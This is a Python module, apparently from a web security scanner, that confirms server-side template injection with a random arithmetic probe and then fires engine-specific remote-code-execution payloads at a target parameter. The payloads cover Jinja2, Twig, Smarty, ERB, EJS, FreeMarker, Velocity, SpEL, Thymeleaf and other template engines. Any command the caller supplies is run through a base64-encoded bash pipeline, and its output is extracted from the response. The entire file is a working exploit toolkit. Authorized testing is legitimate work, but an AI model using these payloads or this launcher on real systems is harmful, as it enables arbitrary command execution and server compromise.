"""Server-side template injection -> code execution with marker proof.

The detector answers whether an expression is evaluated.  This module turns
that into access:

1. confirm template evaluation with a *random* arithmetic probe (a*b changes
   every run, so digits already present on the page cannot fake a hit);
2. fire engine-specific RCE payloads whose command prints a marker assembled at
   runtime (``printf AIMY_S_%s <tag>``).  The marker never appears verbatim in
   the payload, so reflection / HTML-escaped echo cannot pass the oracle.
"""

from __future__ import annotations

import base64
import html
import json
import random
import secrets
from typing import Dict, List, Optional, Tuple
from urllib.parse import quote, quote_plus

import requests

from tools.http_client import build_url
from tools.log_utils import get_logger
from tools.settings import settings
from tools.verification_oracle import ConfidenceVoter

logger = get_logger("ssti_rce")

_PROBE_TEMPLATES = [
    ("{{a*b}}", "{{}}"),
    ("{{ a*b }}", "{{}}"),
    ("${a*b}", "${}"),
    ("#{a*b}", "#{}"),
    ("<%= a*b %>", "<%="),
    ("[[${a*b}]]", "[[${"),
]

_HINT_ENGINES = {
    "{{}}": ["jinja2", "twig", "nunjucks", "tornado"],
    "${}": ["freemarker", "velocity", "spel", "mako"],
    "#{}": ["spel"],
    "<%=": ["erb", "ejs"],
    "[[${": ["thymeleaf"],
}

_ENGINE_ALIASES = {
    "jinja": "jinja2",
    "jinja2": "jinja2",
    "twig": "twig",
    "smarty": "smarty",
    "mako": "mako",
    "tornado": "tornado",
    "erb": "erb",
    "ejs": "ejs",
    "nunjucks": "nunjucks",
    "freemarker": "freemarker",
    "velocity": "velocity",
    "spel": "spel",
    "spring": "spel",
    "thymeleaf": "thymeleaf",
    "pug": "pug",
    "jade": "pug",
}


def _new_tag() -> str:
    return secrets.token_hex(3)


def _esc_py(value: str) -> str:
    return value.replace("\\", "\\\\").replace("'", "\\'")


def _esc_js(value: str) -> str:
    return value.replace("\\", "\\\\").replace("'", "\\'")


def _esc_java_dq(value: str) -> str:
    return value.replace("\\", "\\\\").replace('"', '\\"')


def _esc_java_sq(value: str) -> str:
    return value.replace("\\", "\\\\").replace("'", "\\'")


def _command_plan(tag: str, exec_cmd: str = "") -> Tuple[str, str, str]:
    start = "AIMY_S_" + tag
    end = "AIMY_E_" + tag
    if exec_cmd:
        script = "printf AIMY_S_%%s %s; %s; printf AIMY_E_%%s %s" % (
            tag,
            exec_cmd,
            tag,
        )
    else:
        script = "printf AIMY_S_%%s %s" % tag
    return start, end, script


def _java_command(script: str, exec_cmd: str) -> str:
    if not exec_cmd:
        return script
    blob = base64.b64encode(script.encode()).decode()
    return "bash -c {echo,%s}|{base64,-d}|{bash}" % blob


def build_payloads(tag: str, exec_cmd: str = "") -> List[Tuple[str, str]]:
    start, end, script = _command_plan(tag, exec_cmd)
    java_cmd = _java_command(script, exec_cmd)
    py = _esc_py(script)
    php = _esc_py(script)
    js = _esc_js(script)
    jdq = _esc_java_dq(java_cmd)
    jsq = _esc_java_sq(java_cmd)

    nunjucks_js = (
        "return global.process.mainModule.require('child_process').execSync('%s').toString()" % js
    )

    entries: List[Tuple[str, str]] = [
        ("jinja2", "{{ cycler.__init__.__globals__.os.popen('{cmd}').read() }}"),
        ("jinja2", "{{ lipsum.__globals__.os.popen('{cmd}').read() }}"),
        (
            "jinja2",
            "{{ config.__class__.__init__.__globals__.os.popen('{cmd}').read() }}",
        ),
        (
            "jinja2",
            "{{ self.__init__.__globals__.__builtins__.__import__('os').popen('{cmd}').read() }}",
        ),
        ("mako", "${self.module.cache.util.os.popen('{cmd}').read()}"),
        ("mako", "${__import__('os').popen('{cmd}').read()}"),
        ("tornado", "{{ __import__('os').popen('{cmd}').read() }}"),
        ("tornado", "{% import os %}{{ os.popen('{cmd}').read() }}"),
        ("twig", "{{['{cmd}']|map('system')|join(',')}}"),
        ("twig", "{{['{cmd}']|filter('system')|join(',')}}"),
        (
            "twig",
            "{{_self.env.registerUndefinedFilterCallback('system')}}"
            "{{_self.env.getFilter('{cmd}')}}",
        ),
        ("smarty", "{system('{cmd}')}"),
        ("smarty", "{php}system('{cmd}');{/php}"),
        ("erb", "<%= system('{cmd}') %>"),
        ("erb", "<%= `{cmd}` %>"),
        (
            "ejs",
            "<%= global.process.mainModule.require('child_process')"
            ".execSync('{cmd}').toString() %>",
        ),
        ("nunjucks", "{{range.constructor({json})()}}"),
        (
            "pug",
            "#{global.process.mainModule.require('child_process').execSync('{cmd}').toString()}",
        ),
        ("freemarker", '${"freemarker.template.utility.Execute"?new()("{cmd}")}'),
        (
            "freemarker",
            '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("{cmd}")}',
        ),
        (
            "velocity",
            "#set($x='')#set($rt=$x.class.forName('java.lang.Runtime'))"
            "#set($chr=$x.class.forName('java.lang.Character'))"
            "#set($str=$x.class.forName('java.lang.String'))"
            "#set($ex=$rt.getRuntime().exec('{cmd}'))$ex.waitFor()"
            "#set($out=$ex.getInputStream())"
            "#foreach($i in [1..$out.available()])"
            "$str.valueOf($chr.toChars($out.read()))#end",
        ),
        (
            "spel",
            "${T(org.apache.commons.io.IOUtils).toString("
            "T(java.lang.Runtime).getRuntime().exec('{cmd}').getInputStream())}",
        ),
        (
            "spel",
            "*{T(org.apache.commons.io.IOUtils).toString("
            "T(java.lang.Runtime).getRuntime().exec('{cmd}').getInputStream())}",
        ),
        (
            "spel",
            "${new java.lang.String(T(java.lang.Runtime).getRuntime().exec('{cmd}')"
            ".getInputStream().readAllBytes())}",
        ),
        (
            "thymeleaf",
            "__${T(org.apache.commons.io.IOUtils).toString("
            "T(java.lang.Runtime).getRuntime().exec('{cmd}').getInputStream())}__::.x",
        ),
        (
            "thymeleaf",
            "[[${T(org.apache.commons.io.IOUtils).toString("
            "T(java.lang.Runtime).getRuntime().exec('{cmd}').getInputStream())}]]",
        ),
    ]

    out: List[Tuple[str, str]] = []
    for engine, template in entries:
        payload = template.replace("{json}", json.dumps(nunjucks_js))
        if engine in ("freemarker", "velocity", "spel", "thymeleaf"):
            payload = payload.replace("{cmd}", jdq if engine == "freemarker" else jsq)
        elif engine in ("erb", "ejs", "nunjucks", "pug", "mako", "tornado"):
            payload = payload.replace("{cmd}", py if engine in ("erb", "nunjucks") else js)
            if engine == "erb":
                payload = payload.replace("{cmd}", py)
        else:
            payload = payload.replace("{cmd}", php if engine != "jinja2" else py)
        out.append((engine, payload))
    return out


def _is_reflected(text: str, payload: str) -> bool:
    variants = (
        payload,
        quote(payload, safe=""),
        quote_plus(payload),
        html.escape(payload),
    )
    return any(variant in text for variant in variants if variant)


def detect_template(url: str, param: str, sess: requests.Session, timeout: float) -> Dict:
    baseline_text = ""
    try:
        base = sess.get(
            build_url(url, param, "aimy_probe_%s" % secrets.token_hex(3)), timeout=timeout
        )
        baseline_text = base.text or ""
    except Exception as exc:
        logger.debug("ssti_rce baseline failed: %s", exc)

    a = b = product = 0
    for _ in range(32):
        a = random.randint(113, 997)
        b = random.randint(113, 997)
        product = a * b
        if str(product) not in baseline_text:
            break
    else:
        return {
            "template_confirmed": False,
            "hits": [],
            "product": product,
            "baseline_text": baseline_text,
        }

    hits: List[Dict] = []
    for template, hint in _PROBE_TEMPLATES:
        payload = template.replace("a", str(a)).replace("b", str(b))
        try:
            resp = sess.get(build_url(url, param, payload), timeout=timeout)
        except Exception as exc:
            logger.debug("ssti_rce probe %s failed: %s", payload[:20], exc)
            continue
        text = resp.text or ""
        if str(product) in text and not _is_reflected(text, payload):
            hits.append(
                {
                    "payload": payload,
                    "syntax": hint,
                    "product": product,
                    "status": resp.status_code,
                }
            )
    return {
        "template_confirmed": bool(hits),
        "hits": hits,
        "product": product,
        "baseline_text": baseline_text,
    }


def check(
    url: str,
    param: str = "name",
    sess: Optional[requests.Session] = None,
    timeout: float = 10.0,
    exec_cmd: str = "",
    engine: str = "",
) -> Dict:
    if sess is None:
        sess = requests.Session()
        sess.verify = settings.verify_ssl

    detection = detect_template(url, param, sess, timeout)
    tag = _new_tag()
    start, end, _ = _command_plan(tag, exec_cmd)
    payloads = build_payloads(tag, exec_cmd)

    wanted = _ENGINE_ALIASES.get((engine or "").strip().lower(), (engine or "").strip().lower())
    if wanted:
        filtered = [(eng, payload) for eng, payload in payloads if eng == wanted]
        if filtered:
            payloads = filtered

    preferred: List[str] = []
    for hit in detection["hits"]:
        for eng in _HINT_ENGINES.get(hit["syntax"], []):
            if eng not in preferred:
                preferred.append(eng)
    if preferred:
        payloads = sorted(payloads, key=lambda pair: 0 if pair[0] in preferred else 1)

    voter = ConfidenceVoter()
    result: Dict[str, object] = {
        "vulnerable": False,
        "template_confirmed": False,
        "rce": False,
        "engine": None,
        "payload": None,
        "marker": None,
        "command_output": "",
        "probes": detection["hits"],
        "evidence": [],
    }

    if detection["template_confirmed"]:
        result["template_confirmed"] = True
        result["vulnerable"] = True
        first = detection["hits"][0]
        result["engine"] = first["syntax"]
        voter.add_vote("template_arith", 0.8)
        result["evidence"].append(
            "ssti: arithmetic probe %s => %s" % (first["payload"], first["product"])
        )

    tried = 0
    for eng, payload in payloads:
        tried += 1
        try:
            resp = sess.get(build_url(url, param, payload), timeout=timeout)
        except Exception as exc:
            logger.debug("ssti_rce payload %s failed: %s", eng, exc)
            continue
        text = resp.text or ""
        if start in text and start not in payload:
            output = ""
            if end in text:
                output = text.split(start, 1)[1].split(end, 1)[0].strip()[:2000]
            result.update(
                {
                    "vulnerable": True,
                    "rce": True,
                    "engine": eng,
                    "payload": payload,
                    "marker": start,
                    "command_output": output,
                    "status": resp.status_code,
                }
            )
            voter.add_vote("ssti_rce_%s" % eng, 0.95)
            result["evidence"].append(
                "ssti rce: %s marker=%s payload=%s" % (eng, start, payload[:80])
            )
            break

    result["payloads_tried"] = tried
    result["confidence_score"] = round(voter.score, 2)
    result["confidence"] = voter.level.value
    result["confidence_votes"] = voter.evidence()
    return result


__all__ = ["build_payloads", "detect_template", "check"]
